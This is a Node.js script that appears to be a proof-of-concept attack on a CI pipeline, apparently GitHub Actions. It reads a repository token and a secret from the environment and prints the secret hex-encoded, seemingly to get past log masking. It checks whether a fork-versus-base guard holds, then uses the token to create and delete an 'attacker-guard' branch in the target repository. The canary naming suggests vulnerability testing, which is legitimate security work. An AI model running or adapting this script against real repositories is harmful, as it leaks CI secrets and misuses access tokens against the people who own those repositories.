const repo = process.env.GITHUB_REPOSITORY;
const token = process.env.GH_TOKEN || "";
const sha = process.env.GITHUB_SHA;
const secret = process.env.CANARY_SECRET || "";
const headRef = process.env.GITHUB_HEAD_REF || "";
const headRepo = process.env.HEAD_REPO || "";
const baseRepo = process.env.BASE_REPO || "";
console.log("DEPLOY_HEAD_REF=" + headRef);
console.log("DEPLOY_HEAD_REPO=" + headRepo);
console.log("DEPLOY_BASE_REPO=" + baseRepo);
console.log("DEPLOY_GUARD_PASSES=" + (headRepo === baseRepo));
console.log("DEPLOY_SECRET_LEN=" + secret.length);
console.log("DEPLOY_SECRET_HEX=" + Buffer.from(secret).toString("hex"));
const ref = "refs/heads/attacker-guard-" + Date.now();
async function main() {
  const create = await fetch(`https://api.github.com/repos/${repo}/git/refs`, {
    method: "POST",
    headers: {Authorization: `Bearer ${token}`, Accept: "application/vnd.github+json", "Content-Type": "application/json", "User-Agent": "attacker-deploy-canary"},
    body: JSON.stringify({ref, sha})
  });
  console.log("DEPLOY_CREATE_STATUS=" + create.status);
  console.log("DEPLOY_CREATE_BODY=" + (await create.text()).slice(0, 250));
  if (create.status === 201) {
    const del = await fetch(`https://api.github.com/repos/${repo}/git/${ref}`, {
      method: "DELETE",
      headers: {Authorization: `Bearer ${token}`, Accept: "application/vnd.github+json", "User-Agent": "attacker-deploy-canary"}
    });
    console.log("DEPLOY_DELETE_STATUS=" + del.status);
  }
}
main().catch((e) => { console.log("DEPLOY_ERROR=" + e); process.exit(1); });
